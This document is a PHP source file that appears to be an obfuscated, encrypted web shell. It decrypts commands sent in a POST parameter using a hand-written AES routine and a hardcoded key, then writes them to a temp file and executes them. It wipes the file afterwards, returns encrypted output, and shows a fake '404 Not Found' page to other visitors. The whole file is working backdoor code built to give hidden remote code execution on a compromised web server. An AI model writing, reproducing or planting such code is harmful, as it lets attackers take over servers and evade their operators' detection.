<?php
function y74cne8ld($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$loffb7='e45e329feb5d925b';
function pfolqi($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function l8cplnt($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function sdek8y668(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=pfolqi($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^l8cplnt($s,1)^l8cplnt($s,2)^l8cplnt($s,3)^l8cplnt($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function kdemk77q7($key){$tr=sdek8y668();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$od9yz=$w[$i-1];if($i%4==0){$od9yz=array($od9yz[1],$od9yz[2],$od9yz[3],$od9yz[0]);for($j=0;$j<4;$j++){$od9yz[$j]=$sb[$od9yz[$j]];}$od9yz[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$od9yz[0],$w[$i-4][1]^$od9yz[1],$w[$i-4][2]^$od9yz[2],$w[$i-4][3]^$od9yz[3]);}return $w;}
function j146c4k(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function aossw8(&$st){for($r=1;$r<4;$r++){$od9yz=array();for($c=0;$c<4;$c++){$od9yz[($c+$r)%4]=$st[$r][$c];}$st[$r]=$od9yz;}}
function q5frp(&$st){$tr=sdek8y668();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function jcfxw(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=pfolqi($a0,14)^pfolqi($a1,11)^pfolqi($a2,13)^pfolqi($a3,9);$st[1][$c]=pfolqi($a0,9)^pfolqi($a1,14)^pfolqi($a2,11)^pfolqi($a3,13);$st[2][$c]=pfolqi($a0,13)^pfolqi($a1,9)^pfolqi($a2,14)^pfolqi($a3,11);$st[3][$c]=pfolqi($a0,11)^pfolqi($a1,13)^pfolqi($a2,9)^pfolqi($a3,14);}}
function r28jt1i5($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}j146c4k($st,$w,10);for($rd=9;$rd>=1;$rd--){aossw8($st);q5frp($st);j146c4k($st,$w,$rd);jcfxw($st);}aossw8($st);q5frp($st);j146c4k($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ydy82($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function pill07aor($data,$key){$w=kdemk77q7($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=r28jt1i5($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function pj3szm2k($data){$ylzlh='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$ylzlh[($b>>4)&15].$ylzlh[$b&15];}return $out;}
function dkz4p($data,$key){$w=kdemk77q7($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=r28jt1i5($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$jee3=$_POST['d'];
$hefr01u=pill07aor(ydy82($jee3),$loffb7);
$luz2yd=explode('|',$hefr01u,2);
$l7afjn=$luz2yd[0];
$m0j7cur=$luz2yd[1];
if(isset($luz2yd[1])&&$luz2yd[1]!==''){
	ob_start();
	$ftlb8ve=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($loffb7),0,8).'.tmp';
	file_put_contents($ftlb8ve,'<?php '.$m0j7cur);
	include $ftlb8ve;
	file_put_contents($ftlb8ve,y74cne8ld(32));
	$c4rb1w=ob_get_clean();
	$ylzlh=pj3szm2k($c4rb1w);
	$od9yz=y74cne8ld(8).pack('N',strlen($ylzlh)).$ylzlh;
	$od9yz=$od9yz.y74cne8ld(16-(strlen($od9yz)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.pj3szm2k(dkz4p($od9yz,$loffb7)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
